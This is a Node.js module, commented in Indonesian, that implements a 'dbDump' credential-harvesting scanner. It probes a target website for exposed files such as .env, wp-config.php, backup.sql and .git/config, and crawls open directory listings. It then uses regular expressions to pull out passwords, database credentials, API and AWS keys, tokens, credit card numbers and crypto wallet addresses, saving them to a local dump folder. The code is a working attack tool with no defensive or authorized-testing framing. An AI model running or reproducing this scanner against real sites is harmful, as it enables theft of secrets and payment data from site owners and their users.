const axios = require('axios');
const fs = require('fs');
const path = require('path');
const cheerio = require('cheerio');

// ========================================
// KONFIGURASI
// ========================================
const SENSITIVE_WORDLIST = path.join(__dirname, '../wordlists/sensitive_files.txt');
const DUMP_DIR = '/storage/emulated/0/Download/MHP_Dumps';

// ========================================
// POLA EKSTRAKSI DATA BERHARGA
// ========================================
const EXTRACTION_PATTERNS = {
    email: /[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}/gi,
    password: /(?:password|passwd|pwd|pass)[\s]*[=:][\s]*["']?([^"'\s]+)/gi,
    db_password: /DB_PASSWORD[=:][\s]*["']?([^"'\s]+)/gi,
    db_user: /DB_USERNAME[=:][\s]*["']?([^"'\s]+)/gi,
    db_host: /DB_HOST[=:][\s]*["']?([^"'\s]+)/gi,
    db_name: /DB_DATABASE[=:][\s]*["']?([^"'\s]+)/gi,
    api_key: /(?:api[_-]?key|apikey|API_KEY)[\s]*[=:][\s]*["']?([^"'\s]+)/gi,
    secret_key: /(?:secret[_-]?key|SECRET_KEY)[\s]*[=:][\s]*["']?([^"'\s]+)/gi,
    token: /(?:token|access_token|auth_token|bearer)[\s]*[=:][\s]*["']?([^"'\s]+)/gi,
    jwt: /eyJ[a-zA-Z0-9_-]*\.[a-zA-Z0-9_-]*\.[a-zA-Z0-9_-]*/gi,
    aws_key: /AWS_ACCESS_KEY_ID[=:][\s]*["']?([^"'\s]+)/gi,
    aws_secret: /AWS_SECRET_ACCESS_KEY[=:][\s]*["']?([^"'\s]+)/gi,
    vcc: /\b\d{4}[- ]?\d{4}[- ]?\d{4}[- ]?\d{4}\b/g,
    cc: /\b(?:\d[ -]*?){13,19}\b/g,
    bitcoin: /[13][a-km-zA-HJ-NP-Z1-9]{25,34}/g,
    ethereum: /0x[a-fA-F0-9]{40}/g,
    url: /https?:\/\/[^\s"'<>]+/gi,
    ip: /\b(?:\d{1,3}\.){3}\d{1,3}\b/g,
    phone: /(?:\+62|62|0)[0-9\s-]{9,15}/g,
};

// ========================================
// FUNGSI SIMPAN HASIL KE FILE
// ========================================
function saveToFile(targetUrl, data) {
    try {
        if (!fs.existsSync(DUMP_DIR)) {
            fs.mkdirSync(DUMP_DIR, { recursive: true });
        }
        const timestamp = new Date().toISOString().replace(/[:.]/g, '-');
        const hostname = new URL(targetUrl).hostname;
        const filename = `${hostname}_${timestamp}.json`;
        const filepath = path.join(DUMP_DIR, filename);
        fs.writeFileSync(filepath, JSON.stringify(data, null, 2));
        console.log(`💾 Saved: ${filepath}`);
        return filepath;
    } catch (e) {
        console.error(`❌ Save failed: ${e.message}`);
        return null;
    }
}

// ========================================
// EKSTRAK DATA DARI KONTEN
// ========================================
function extractData(content, fileUrl) {
    const text = typeof content === 'string' ? content : JSON.stringify(content);
    const extracted = {};
    
    for (const [key, pattern] of Object.entries(EXTRACTION_PATTERNS)) {
        const matches = [...text.matchAll(pattern)].map(m => m[1] || m[0]);
        if (matches.length > 0) {
            extracted[key] = [...new Set(matches)].slice(0, 10);
        }
    }
    
    // Ekstrak semua variabel dari .env
    if (fileUrl.includes('.env') || text.includes('DB_PASSWORD')) {
        const envVars = {};
        const lines = text.split('\n');
        lines.forEach(line => {
            const match = line.match(/^([A-Z_][A-Z0-9_]*)[=:]\s*(.+)$/);
            if (match) {
                envVars[match[1]] = match[2].trim();
            }
        });
        if (Object.keys(envVars).length > 0) {
            extracted.env_vars = envVars;
        }
    }
    
    return extracted;
}

// ========================================
// DOWNLOAD & PARSE FILE
// ========================================
async function fetchAndParse(url, word) {
    try {
        const response = await axios.get(url, {
            timeout: 15000,
            headers: { 'User-Agent': 'Mozilla/5.0 (compatible; MHPBot/1.0)' },
            maxRedirects: 3,
            validateStatus: (s) => s === 200
        });
        
        if (response.status !== 200) return null;
        
        const content = response.data;
        const text = typeof content === 'string' ? content : JSON.stringify(content);
        const extracted = extractData(text, url);
        
        // Deteksi directory listing
        const isDirectoryListing = text.includes('<title>Index of') || text.includes('<h1>Index of');
        const crawledLinks = [];
        
        if (isDirectoryListing) {
            const $ = cheerio.load(text);
            $('a').each((i, el) => {
                const href = $(el).attr('href');
                if (href && href !== '../' && !href.startsWith('?') && !href.startsWith('/')) {
                    crawledLinks.push(url + href);
                }
            });
        }
        
        return {
            file: url,
            extracted: extracted,
            raw: text.substring(0, 3000),
            isDirectoryListing: isDirectoryListing,
            crawledLinks: crawledLinks.slice(0, 50)
        };
    } catch (e) {
        return null;
    }
}

// ========================================
// MAIN DBDUMP FUNCTION
// ========================================
async function dbDump(targetUrl) {
    let baseUrl = targetUrl.trim();
    if (!baseUrl.startsWith('http')) baseUrl = 'http://' + baseUrl;
    if (!baseUrl.endsWith('/')) baseUrl += '/';
    
    console.log(`🔍 [DBDUMP] Scanning ${baseUrl}`);
    
    // Baca wordlist
    let words = [];
    try {
        const content = fs.readFileSync(SENSITIVE_WORDLIST, 'utf8');
        words = content.split('\n')
            .map(w => w.trim())
            .filter(w => w && !w.startsWith('#') && !w.includes(' '));
    } catch (e) {
        words = ['.env', '.env.backup', 'config.php', 'backup.sql', 'wp-config.php', '.git/config', 'credentials.txt'];
    }
    
    console.log(`   📚 ${words.length} words loaded`);
    
    const foundFiles = [];
    const extractedData = [];
    const allCrawledLinks = [];
    
    // Scan wordlist
    for (const word of words) {
        const url = baseUrl + word;
        try {
            const headRes = await axios.head(url, { timeout: 5000, validateStatus: (s) => s < 500 });
            if (headRes.status === 200) {
                foundFiles.push(url);
                console.log(`   ✅ Found: ${url}`);
                
                const parsed = await fetchAndParse(url, word);
                if (parsed) {
                    extractedData.push(parsed);
                    if (parsed.crawledLinks.length > 0) {
                        allCrawledLinks.push(...parsed.crawledLinks);
                        console.log(`   📂 Crawled ${parsed.crawledLinks.length} links`);
                    }
                }
            }
        } catch (e) {}
        
        // Delay kecil biar gak kena rate limit
        if (foundFiles.length % 10 === 0) await new Promise(r => setTimeout(r, 100));
    }
    
    // Gabungkan semua link unik
    const allFiles = [...new Set([...foundFiles, ...allCrawledLinks])];
    
    // Simpan hasil
    const savedPath = saveToFile(baseUrl, {
        target: baseUrl,
        scanned: words.length,
        found: allFiles.length,
        files: allFiles,
        extracted: extractedData
    });
    
    return {
        target: baseUrl,
        scanned: words.length,
        found: allFiles.length,
        files: allFiles,
        extracted: extractedData,
        saved_to: savedPath
    };
}

module.exports = { dbDump };
